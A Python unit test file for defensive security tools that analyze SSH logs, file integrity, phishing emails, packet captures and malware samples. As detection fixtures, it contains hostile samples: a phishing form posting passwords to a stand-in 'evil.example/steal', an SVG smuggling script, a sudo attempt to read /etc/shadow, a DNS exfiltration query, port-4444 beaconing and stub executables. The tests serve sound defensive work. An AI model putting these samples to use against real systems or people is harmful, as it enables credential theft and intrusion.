#!/usr/bin/env python3
# Copyright (c) 2026 Alexandru Iosif Mocanu (Sonelu). All rights reserved.
"""Deep unit & adversarial tests for Blue Team Batch 1: ssh, fim, phish, pcap, triage (55 tests)."""

import email.message
import gzip
import io
import json
import struct
import tempfile
import unittest
from pathlib import Path

from tests.tools import load_tool, run_tool_cli


class TestBlueSSHLogAnalyzer(unittest.TestCase):
    """11 focused tests for blue/log_analyzer.py (ssh)."""

    @classmethod
    def setUpClass(cls):
        cls.mod = load_tool("blue/log_analyzer.py")

    def test_01_help_cli(self):
        p = run_tool_cli("blue/log_analyzer.py", ["--help"])
        self.assertEqual(p.returncode, 0)
        self.assertIn("--window", p.stdout)

    def test_02_demo_cli(self):
        p = run_tool_cli("blue/log_analyzer.py", ["--demo"])
        self.assertEqual(p.returncode, 0)
        self.assertIn("COMPROMISED", p.stdout)
        self.assertIn("T1548.003", p.stdout)

    def test_03_ipv4_brute_force_and_spray(self):
        lines = [
            f"Oct 15 10:00:0{i} srv sshd[1]: Failed password for invalid user u{i} from 203.0.113.10 port 5000{i} ssh2"
            for i in range(1, 7)
        ]
        tel = self.mod.parse_lines(lines)
        self.assertEqual(tel["failed"]["203.0.113.10"], 6)
        self.assertEqual(len(tel["failed_users"]["203.0.113.10"]), 6)

    def test_04_ipv6_attacker_detection(self):
        lines = [
            f"2026-10-15T10:00:0{i}+00:00 srv sshd[2]: Failed password for root from 2001:db8:cafe::99 port 5100{i} ssh2"
            for i in range(1, 6)
        ]
        tel = self.mod.parse_lines(lines)
        self.assertEqual(tel["failed"]["2001:db8:cafe::99"], 5)
        self.assertIn("IPv6", self.mod.resolve_geo_asn("2001:db8:cafe::99"))

    def test_05_chronological_compromise_detected(self):
        lines = [
            f"2026-10-15T10:00:0{i}Z srv sshd[3]: Failed password for bob from 198.51.100.55 port 4000{i} ssh2"
            for i in range(1, 6)
        ] + ["2026-10-15T10:00:25Z srv sshd[3]: Accepted password for bob from 198.51.100.55 port 40099 ssh2"]
        tel = self.mod.parse_lines(lines)
        comp = self.mod.detect_compromises({"198.51.100.55"}, tel["failed_times"], tel["successes"])
        self.assertEqual(len(comp), 1)
        self.assertEqual(comp[0]["user"], "bob")

    def test_06_chronological_anti_false_positive(self):
        # Legitimate admin login BEFORE later brute-force must NOT trigger COMPROMISED
        lines = [
            "2026-10-15T08:00:00Z srv sshd[3]: Accepted publickey for admin from 198.51.100.70 port 40000 ssh2",
        ] + [
            f"2026-10-15T10:00:0{i}Z srv sshd[3]: Failed password for root from 198.51.100.70 port 4000{i} ssh2"
            for i in range(1, 6)
        ]
        tel = self.mod.parse_lines(lines)
        comp = self.mod.detect_compromises({"198.51.100.70"}, tel["failed_times"], tel["successes"])
        self.assertEqual(comp, [])

    def test_07_windows_event_4625_and_4624(self):
        lines = [
            f"2026-10-15 10:08:1{i} DC1 EventID=4625 TargetUserName=admin IpAddress=192.0.2.44"
            for i in range(5)
        ] + ["2026-10-15 10:08:25 DC1 EventID=4624 TargetUserName=admin IpAddress=192.0.2.44"]
        tel = self.mod.parse_lines(lines)
        self.assertEqual(tel["failed"]["192.0.2.44"], 5)
        comp = self.mod.detect_compromises({"192.0.2.44"}, tel["failed_times"], tel["successes"])
        self.assertEqual(len(comp), 1)

    def test_08_sudo_privilege_escalation_detection(self):
        lines = [
            "Oct 15 10:05:45 prod sudo: bob : user NOT in sudoers ; TTY=pts/0 ; USER=root ; COMMAND=/bin/bash",
            "Oct 15 10:06:00 prod sudo: eve : 3 incorrect password attempts ; COMMAND=/usr/bin/cat /etc/shadow",
        ]
        tel = self.mod.parse_lines(lines)
        self.assertEqual(len(tel["sudo_alerts"]), 2)
        self.assertEqual(tel["sudo_alerts"][0]["user"], "bob")

    def test_09_rotated_gzip_log_reading(self):
        with tempfile.TemporaryDirectory() as tmp:
            gz_path = Path(tmp) / "auth.log.1.gz"
            payload = "\n".join(
                f"Oct 15 11:00:0{i} srv sshd[9]: Failed password for root from 203.0.113.88 port 500{i} ssh2"
                for i in range(1, 7)
            )
            with gzip.open(gz_path, "wt", encoding="utf-8") as fh:
                fh.write(payload)
            p = run_tool_cli("blue/log_analyzer.py", [str(gz_path)])
            self.assertEqual(p.returncode, 0)
            self.assertIn("203.0.113.88", p.stdout)

    def test_10_json_and_csv_exports(self):
        with tempfile.TemporaryDirectory() as tmp:
            jout = Path(tmp) / "ssh.json"
            cout = Path(tmp) / "ssh.csv"
            self.assertEqual(run_tool_cli("blue/log_analyzer.py", ["--demo", "-o", str(jout)]).returncode, 0)
            self.assertEqual(run_tool_cli("blue/log_analyzer.py", ["--demo", "-o", str(cout)]).returncode, 0)
            data = json.loads(jout.read_text(encoding="utf-8"))
            self.assertGreaterEqual(len(data["flagged_ips"]), 3)
            self.assertIn("sudo_alerts", data)
            self.assertIn("attack_pattern", cout.read_text(encoding="utf-8"))

    def test_11_missing_file_returns_error(self):
        p = run_tool_cli("blue/log_analyzer.py", ["nonexistent_auth_file_xyz.log"])
        self.assertEqual(p.returncode, 1)


class TestBlueFIM(unittest.TestCase):
    """11 focused tests for blue/fim.py (fim)."""

    @classmethod
    def setUpClass(cls):
        cls.mod = load_tool("blue/fim.py")

    def test_01_help_cli(self):
        p = run_tool_cli("blue/fim.py", ["--help"])
        self.assertEqual(p.returncode, 0)
        self.assertIn("baseline", p.stdout)

    def test_02_demo_cli(self):
        p = run_tool_cli("blue/fim.py", ["--demo"])
        self.assertEqual(p.returncode, 0)
        self.assertIn("TAMPERED", p.stdout)

    def test_03_init_and_clean_check(self):
        with tempfile.TemporaryDirectory() as tmp:
            d = Path(tmp) / "app"
            d.mkdir()
            (d / "index.html").write_text("<h1>OK</h1>", encoding="utf-8")
            base = Path(tmp) / "base.json"
            self.assertEqual(run_tool_cli("blue/fim.py", ["init", str(d), "-b", str(base)]).returncode, 0)
            self.assertEqual(run_tool_cli("blue/fim.py", ["check", str(d), "-b", str(base)]).returncode, 0)

    def test_04_detects_added_modified_deleted(self):
        with tempfile.TemporaryDirectory() as tmp:
            d = Path(tmp) / "app"
            d.mkdir()
            (d / "a.txt").write_text("orig", encoding="utf-8")
            (d / "b.txt").write_text("keep", encoding="utf-8")
            base = Path(tmp) / "base.json"
            self.mod.save_baseline(d, base)
            (d / "a.txt").write_text("tampered", encoding="utf-8")
            (d / "b.txt").unlink()
            (d / "shell.php").write_text("<?php ?>", encoding="utf-8")
            p = run_tool_cli("blue/fim.py", ["check", str(d), "-b", str(base)])
            self.assertEqual(p.returncode, 2)
            self.assertIn("[ADDED]", p.stdout)
            self.assertIn("[MODIFIED]", p.stdout)
            self.assertIn("[DELETED]", p.stdout)

    def test_05_hmac_valid_signature(self):
        with tempfile.TemporaryDirectory() as tmp:
            d = Path(tmp) / "app"
            d.mkdir()
            (d / "cfg.ini").write_text("mode=prod", encoding="utf-8")
            base = Path(tmp) / "base.json"
            self.mod.save_baseline(d, base, hmac_key="super_secret_key")
            ok, msg = self.mod.verify_baseline_hmac(json.loads(base.read_text(encoding="utf-8")), "super_secret_key")
            self.assertTrue(ok)
            self.assertIn("VALID", msg)

    def test_06_hmac_tampered_baseline_rejected(self):
        with tempfile.TemporaryDirectory() as tmp:
            d = Path(tmp) / "app"
            d.mkdir()
            (d / "cfg.ini").write_text("mode=prod", encoding="utf-8")
            base = Path(tmp) / "base.json"
            self.mod.save_baseline(d, base, hmac_key="k123")
            data = json.loads(base.read_text(encoding="utf-8"))
            data["files"]["cfg.ini"]["sha256"] = "0" * 64
            base.write_text(json.dumps(data), encoding="utf-8")
            p = run_tool_cli("blue/fim.py", ["check", str(d), "-b", str(base), "-k", "k123"])
            self.assertEqual(p.returncode, 3)

    def test_07_hmac_missing_key_rejected(self):
        with tempfile.TemporaryDirectory() as tmp:
            d = Path(tmp) / "app"
            d.mkdir()
            (d / "cfg.ini").write_text("mode=prod", encoding="utf-8")
            base = Path(tmp) / "base.json"
            self.mod.save_baseline(d, base, hmac_key="k123")
            p = run_tool_cli("blue/fim.py", ["check", str(d), "-b", str(base)])
            self.assertEqual(p.returncode, 3)

    def test_08_fimignore_and_cli_ignore(self):
        with tempfile.TemporaryDirectory() as tmp:
            d = Path(tmp) / "app"
            d.mkdir()
            (d / ".fimignore").write_text("*.tmp\n# comment\n", encoding="utf-8")
            (d / "good.py").write_text("x=1", encoding="utf-8")
            (d / "skip.tmp").write_text("t", encoding="utf-8")
            (d / "skip.log").write_text("l", encoding="utf-8")
            pats = self.mod.load_ignore_patterns(d, "*.log")
            recs, ignored = self.mod.scan(d, Path(tmp) / "b.json", pats)
            self.assertIn("good.py", recs)
            self.assertNotIn("skip.tmp", recs)
            self.assertNotIn("skip.log", recs)
            self.assertGreaterEqual(ignored, 2)

    def test_09_permission_change_detected_in_compare(self):
        old = {"a.sh": {"sha256": "abc", "mode": "0o644"}}
        new = {"a.sh": {"sha256": "abc", "mode": "0o777"}}
        added, mod, perm, deleted = self.mod.compare(old, new)
        self.assertEqual((added, mod, deleted), ([], [], []))
        self.assertEqual(len(perm), 1)
        self.assertIn("0o777", perm[0])

    def test_10_json_export_on_check(self):
        with tempfile.TemporaryDirectory() as tmp:
            d = Path(tmp) / "app"
            d.mkdir()
            (d / "x.txt").write_text("1", encoding="utf-8")
            base = Path(tmp) / "base.json"
            out = Path(tmp) / "fim_out.json"
            self.mod.save_baseline(d, base)
            (d / "x.txt").write_text("2", encoding="utf-8")
            self.assertEqual(run_tool_cli("blue/fim.py", ["check", str(d), "-b", str(base), "-o", str(out)]).returncode, 2)
            payload = json.loads(out.read_text(encoding="utf-8"))
            self.assertEqual(payload["modified"], ["x.txt"])

    def test_11_nonexistent_dir_error(self):
        p = run_tool_cli("blue/fim.py", ["init", "nonexistent_fim_dir_xyz"])
        self.assertEqual(p.returncode, 1)


class TestBluePhishingAnalyzer(unittest.TestCase):
    """11 focused tests for blue/phishing_analyzer.py (phish)."""

    @classmethod
    def setUpClass(cls):
        cls.mod = load_tool("blue/phishing_analyzer.py")

    def test_01_help_cli(self):
        p = run_tool_cli("blue/phishing_analyzer.py", ["--help"])
        self.assertEqual(p.returncode, 0)
        self.assertIn("--ti-lookup", p.stdout)

    def test_02_demo_cli(self):
        p = run_tool_cli("blue/phishing_analyzer.py", ["--demo"])
        self.assertEqual(p.returncode, 0)
        self.assertIn("VERDICT:", p.stdout)

    def test_03_psl_base_domain_extraction(self):
        self.assertEqual(self.mod.base_domain("mail.login.bank.co.uk"), "bank.co.uk")
        self.assertEqual(self.mod.base_domain("sub.portal.example.com.ro"), "example.com.ro")
        self.assertEqual(self.mod.base_domain("198.51.100.4"), "198.51.100.4")

    def test_04_auth_spf_dkim_dmarc_failures(self):
        msg = email.message.EmailMessage()
        msg["Authentication-Results"] = "mx.example; spf=fail; dkim=fail; dmarc=fail"
        findings = self.mod.check_auth(msg)
        fails = [f for f in findings if f[0] == "FAIL"]
        self.assertEqual(len(fails), 3)

    def test_05_deceptive_link_and_raw_ip(self):
        html = '<a href="http://198.51.100.5/login">https://paypal.com/verify</a>'
        findings, urls = self.mod.check_links_and_html("", html)
        joined = " ".join(f[1] for f in findings)
        self.assertIn("Deceptive link", joined)
        self.assertIn("raw IP", joined)
        self.assertEqual(len(urls), 1)

    def test_06_punycode_idn_homograph(self):
        findings, _ = self.mod.check_links_and_html("Visit https://xn--pypal-4ve.com/login", "")
        self.assertTrue(any("Punycode" in f[1] for f in findings))

    def test_07_html_form_iframe_and_pixel(self):
        html = (
            '<form action="https://evil.example/steal"><input type="password"></form>'
            '<iframe src="https://evil.example/frame"></iframe>'
            '<img src="https://track.example/px.gif" width="1" height="1">'
            '<a href="javascript:alert(1)">Click</a>'
        )
        findings, _ = self.mod.check_links_and_html("", html)
        joined = " ".join(f[1] for f in findings)
        self.assertIn("<form>", joined)
        self.assertIn("<iframe>", joined)
        self.assertIn("tracking pixel", joined)
        self.assertIn("javascript:", joined)

    def test_08_svg_and_html_smuggling_attachments(self):
        att = [
            ("invoice.svg", b"<svg onload='atob(\"YWJj\")'><script>window.location='http://evil'</script></svg>"),
            ("doc.html", b"<html><body><script>Blob([])</script></body></html>"),
        ]
        findings, iocs = self.mod.check_attachments(att)
        fails = [f for f in findings if f[0] == "FAIL"]
        self.assertEqual(len(fails), 2)
        self.assertTrue(all("smuggling" in f[1] for f in fails))
        self.assertEqual(len(iocs), 2)

    def test_09_double_extension_and_archive_attachments(self):
        att = [("report.pdf.exe", b"MZ..."), ("docs.zip", b"PK\x03\x04")]
        findings, _ = self.mod.check_attachments(att)
        self.assertTrue(any("Double extension" in f[1] for f in findings))
        self.assertTrue(any("Compressed archive" in f[1] for f in findings))

    def test_10_received_hop_time_skew_anomaly(self):
        msg = email.message.EmailMessage()
        # Newest-first Received headers where older hop claims +2 hours in the future
        msg["Received"] = "from mx2.example ([198.51.100.2]); Thu, 31 Dec 2026 10:00:00 +0000"
        msg["Received"] = "from spoofed.bad ([203.0.113.9]); Thu, 31 Dec 2026 12:30:00 +0000"
        findings = self.mod.check_received_hops(msg)
        self.assertTrue(any("timestamp anomaly" in f[1] for f in findings))

    def test_11_json_and_csv_ioc_export(self):
        with tempfile.TemporaryDirectory() as tmp:
            jout = Path(tmp) / "phish.json"
            cout = Path(tmp) / "phish.csv"
            self.assertEqual(run_tool_cli("blue/phishing_analyzer.py", ["--demo", "-o", str(jout)]).returncode, 0)
            self.assertEqual(run_tool_cli("blue/phishing_analyzer.py", ["--demo", "-o", str(cout)]).returncode, 0)
            data = json.loads(jout.read_text(encoding="utf-8"))
            self.assertIn("iocs", data)
            self.assertIn("defanged", cout.read_text(encoding="utf-8"))


class TestBluePCAPHunter(unittest.TestCase):
    """11 focused tests for blue/pcap_hunter.py (pcap)."""

    @classmethod
    def setUpClass(cls):
        cls.mod = load_tool("blue/pcap_hunter.py")

    def _wrap_pcap(self, frames: list[tuple[float, bytes]]) -> bytes:
        buf = io.BytesIO()
        buf.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
        for ts, frame in frames:
            sec = int(ts)
            usec = int((ts - sec) * 1_000_000)
            buf.write(struct.pack("<IIII", sec, usec, len(frame), len(frame)))
            buf.write(frame)
        return buf.getvalue()

    def test_01_help_cli(self):
        p = run_tool_cli("blue/pcap_hunter.py", ["--help"])
        self.assertEqual(p.returncode, 0)
        self.assertIn("--save-demo", p.stdout)

    def test_02_demo_cli_and_json_export(self):
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "pcap.json"
            p = run_tool_cli("blue/pcap_hunter.py", ["--demo", "-o", str(out)])
            self.assertEqual(p.returncode, 0)
            data = json.loads(out.read_text(encoding="utf-8"))
            self.assertGreaterEqual(data["alerts_count"], 5)

    def test_03_pcapng_section_and_epb_parsing(self):
        frame = self.mod._arp_reply(b"\xaa\xbb\xcc\xdd\xee\x01", "192.168.1.5")
        shb = struct.pack("<IIIHHqI", 0x0A0D0D0A, 28, 0x1A2B3C4D, 1, 0, -1, 28)
        idb = struct.pack("<IIHHII", 1, 20, 1, 0, 65535, 20)
        pad = (4 - (len(frame) % 4)) % 4
        epb_len = 32 + len(frame) + pad
        epb = struct.pack("<IIIIIII", 6, epb_len, 0, 0, 1000000, len(frame), len(frame)) + frame + (b"\x00" * pad) + struct.pack("<I", epb_len)
        pkts = list(self.mod.read_capture(io.BytesIO(shb + idb + epb)))
        self.assertEqual(len(pkts), 1)
        self.assertEqual(pkts[0][3], "PCAPNG")

    def test_04_syn_port_scan_detection(self):
        frames = [(1000.0 + i * 0.1, self.mod._tcp_pkt("198.51.100.1", "10.0.0.5", 40000 + i, 20 + i, 0x02)) for i in range(12)]
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "scan.json"
            self.mod.analyze_pcap(io.BytesIO(self._wrap_pcap(frames)), "mem", port_scan_threshold=10, output_path=str(out))
            data = json.loads(out.read_text(encoding="utf-8"))
            self.assertEqual(len(data["port_scans"]), 1)

    def test_05_arp_spoofing_detection(self):
        frames = [
            (1.0, self.mod._arp_reply(b"\x00\x11\x22\x33\x44\x01", "192.168.1.1")),
            (2.0, self.mod._arp_reply(b"\xde\xad\xbe\xef\x00\x02", "192.168.1.1")),
        ]
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "arp.json"
            self.mod.analyze_pcap(io.BytesIO(self._wrap_pcap(frames)), "mem", output_path=str(out))
            data = json.loads(out.read_text(encoding="utf-8"))
            self.assertIn("192.168.1.1", data["arp_spoofing"])

    def test_06_dns_tunneling_high_entropy(self):
        dom = "a8f39c1e7b2d4f0a9c8e1b3d5f7a2c4e6b8d0a1f.exfil.example.com"
        frames = [(1.0, self.mod._dns_query_pkt("10.0.0.5", "8.8.8.8", dom))]
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "dns.json"
            self.mod.analyze_pcap(io.BytesIO(self._wrap_pcap(frames)), "mem", output_path=str(out))
            data = json.loads(out.read_text(encoding="utf-8"))
            self.assertEqual(len(data["dns_tunneling"]), 1)

    def test_07_icmp_covert_tunneling(self):
        payload = bytes(range(256))[:180]
        frames = [(1.0, self.mod._icmp_echo_pkt("10.0.0.9", "203.0.113.5", payload))]
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "icmp.json"
            self.mod.analyze_pcap(io.BytesIO(self._wrap_pcap(frames)), "mem", output_path=str(out))
            data = json.loads(out.read_text(encoding="utf-8"))
            self.assertEqual(len(data["icmp_tunneling"]), 1)

    def test_08_tcp_stream_reassembly_credentials(self):
        # Split FTP USER and PASS across 2 sequential TCP segments
        p1 = self.mod._tcp_pkt("10.0.0.8", "10.0.0.2", 50000, 21, 0x18, b"USER admin\r\n", seq=100)
        p2 = self.mod._tcp_pkt("10.0.0.8", "10.0.0.2", 50000, 21, 0x18, b"PASS Hunter2!\r\n", seq=112)
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "creds.json"
            self.mod.analyze_pcap(io.BytesIO(self._wrap_pcap([(1.0, p1), (1.1, p2)])), "mem", output_path=str(out))
            data = json.loads(out.read_text(encoding="utf-8"))
            self.assertGreaterEqual(len(data["cleartext_credentials"]), 1)

    def test_09_c2_periodic_beaconing(self):
        frames = [
            (1000.0 + i * 15.0, self.mod._tcp_pkt("10.0.0.5", "203.0.113.77", 50100 + i, 4444, 0x02))
            for i in range(6)
        ]
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "c2.json"
            self.mod.analyze_pcap(io.BytesIO(self._wrap_pcap(frames)), "mem", output_path=str(out))
            data = json.loads(out.read_text(encoding="utf-8"))
            self.assertEqual(len(data["c2_beacons"]), 1)

    def test_10_clean_capture_zero_alerts(self):
        frames = [(1.0, self.mod._tcp_pkt("10.0.0.5", "93.184.216.34", 50001, 443, 0x02))]
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "clean.json"
            self.mod.analyze_pcap(io.BytesIO(self._wrap_pcap(frames)), "mem", output_path=str(out))
            data = json.loads(out.read_text(encoding="utf-8"))
            self.assertEqual(data["alerts_count"], 0)

    def test_11_corrupted_file_rejected(self):
        with self.assertRaises(ValueError):
            list(self.mod.read_capture(io.BytesIO(b"NOT_A_PCAP_FILE_AT_ALL")))


class TestBlueMalwareTriage(unittest.TestCase):
    """11 focused tests for blue/malware_triage.py (triage)."""

    @classmethod
    def setUpClass(cls):
        cls.mod = load_tool("blue/malware_triage.py")

    def _build_minimal_elf64(self, rwx: bool = True, stripped: bool = True) -> bytes:
        # 64-byte ELF64 header + 1 PT_LOAD program header (56B) + 2 section headers (2*64B) + shstrtab
        e_phoff = 64
        e_shoff = 64 + 56
        shstr_off = e_shoff + 128
        shstr = b"\x00.shstrtab\x00UPX0\x00"
        ehdr = (
            b"\x7fELF\x02\x01\x01" + b"\x00" * 9
            + struct.pack("<HHIQQQIHHHHHH", 2, 62, 1, 0, e_phoff, e_shoff, 0, 64, 56, 1, 64, 2, 0)
        )
        p_flags = 7 if rwx else 5  # PF_R|PF_W|PF_X vs PF_R|PF_X
        phdr = struct.pack("<IIQQQQQQ", 1, p_flags, 0, 0, 0, 0, 0, 0)
        sh0 = struct.pack("<IIQQQQIIQQ", 1, 3, 0, 0, shstr_off, len(shstr), 0, 0, 1, 0)
        sh1_type = 1 if stripped else 2  # SHT_PROGBITS vs SHT_SYMTAB
        sh1 = struct.pack("<IIQQQQIIQQ", 11, sh1_type, 0x7 if rwx else 0x6, 0, shstr_off, len(shstr), 0, 0, 1, 0)
        return ehdr + phdr + sh0 + sh1 + shstr

    def test_01_help_cli(self):
        p = run_tool_cli("blue/malware_triage.py", ["--help"])
        self.assertEqual(p.returncode, 0)
        self.assertIn("--generate-yara", p.stdout)

    def test_02_demo_cli_returns_code_2(self):
        p = run_tool_cli("blue/malware_triage.py", ["--demo"])
        self.assertEqual(p.returncode, 2)
        self.assertIn("UPX0", p.stdout)

    def test_03_magic_masquerade_pe_as_pdf(self):
        name, data = self.mod.build_demo_pe_sample()
        res = self.mod.analyze_sample(name, data)
        self.assertGreaterEqual(res["masquerading_points"], 35)
        self.assertEqual(res["risk_score"], 100)

    def test_04_pe_section_rwx_and_packer(self):
        _, data = self.mod.build_demo_pe_sample()
        secs = self.mod.parse_pe_sections(data)
        self.assertEqual(len(secs), 2)
        self.assertTrue(any(s["is_rwx"] and s["is_packer"] for s in secs))

    def test_05_pe_zeroed_timestamp_anomaly(self):
        dos = bytearray(0x80)
        dos[0:2] = b"MZ"
        dos[0x3C:0x40] = struct.pack("<I", 0x80)
        coff = struct.pack("<HHIIIHH", 0x8664, 1, 0, 0, 0, 0, 0x0022)
        sec = b".text\x00\x00\x00" + struct.pack("<IIIIIIHHI", 32, 0x1000, 32, 0xC0, 0, 0, 0, 0, 0x60000020)
        blob = bytes(dos) + b"PE\x00\x00" + coff + sec + b"\x90" * 32
        meta = self.mod.parse_pe_metadata(blob, self.mod.parse_pe_sections(blob))
        self.assertIsNotNone(meta["timestamp_anomaly"])

    def test_06_elf64_rwx_and_stripped_parser(self):
        elf_bytes = self._build_minimal_elf64(rwx=True, stripped=True)
        res = self.mod.analyze_sample("dropper.elf", elf_bytes)
        self.assertIsNotNone(res["elf_info"])
        self.assertEqual(res["elf_info"]["bits"], 64)
        self.assertEqual(res["elf_info"]["arch"], "x86_64 (AMD64)")
        self.assertTrue(res["elf_info"]["stripped"])
        self.assertEqual(res["elf_info"]["rwx_segments"], 1)
        self.assertTrue(any("RWX" in a for a in res["elf_alerts"]))

    def test_07_elf_masqueraded_as_jpg(self):
        elf_bytes = self._build_minimal_elf64(rwx=False, stripped=False)
        res = self.mod.analyze_sample("photo.jpg", elf_bytes)
        self.assertGreaterEqual(res["masquerading_points"], 35)
        self.assertFalse(res["elf_info"]["stripped"])

    def test_08_benign_text_clean_exit_0(self):
        with tempfile.TemporaryDirectory() as tmp:
            fp = Path(tmp) / "notes.txt"
            fp.write_text("Hello world, meeting notes for Friday.\n" * 10, encoding="utf-8")
            p = run_tool_cli("blue/malware_triage.py", [str(fp)])
            self.assertEqual(p.returncode, 0)
            self.assertIn("LIKELY CLEAN", p.stdout)

    def test_09_yara_rule_generation(self):
        name, data = self.mod.build_demo_pe_sample()
        res = self.mod.analyze_sample(name, data)
        yar = self.mod.generate_yara_rule(res)
        self.assertIn("rule MalTriage_", yar)
        self.assertIn("uint16(0) == 0x5A4D", yar)

    def test_10_sarif_and_json_export(self):
        with tempfile.TemporaryDirectory() as tmp:
            sout = Path(tmp) / "triage.sarif"
            jout = Path(tmp) / "triage.json"
            self.assertEqual(run_tool_cli("blue/malware_triage.py", ["--demo", "-o", str(sout)]).returncode, 2)
            self.assertEqual(run_tool_cli("blue/malware_triage.py", ["--demo", "-o", str(jout)]).returncode, 2)
            sarif = json.loads(sout.read_text(encoding="utf-8"))
            self.assertEqual(sarif["version"], "2.1.0")
            self.assertGreaterEqual(len(sarif["runs"][0]["results"]), 1)

    def test_11_batch_directory_scan_and_missing_target(self):
        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / "clean.txt").write_text("plain text", encoding="utf-8")
            _, pe = self.mod.build_demo_pe_sample()
            (Path(tmp) / "evil.pdf").write_bytes(pe)
            p = run_tool_cli("blue/malware_triage.py", [tmp])
            self.assertEqual(p.returncode, 2)
            self.assertIn("Batch Quarantine Scan", p.stdout)
        self.assertEqual(run_tool_cli("blue/malware_triage.py", ["missing_sample_xyz.bin"]).returncode, 1)


if __name__ == "__main__":
    unittest.main(verbosity=2)
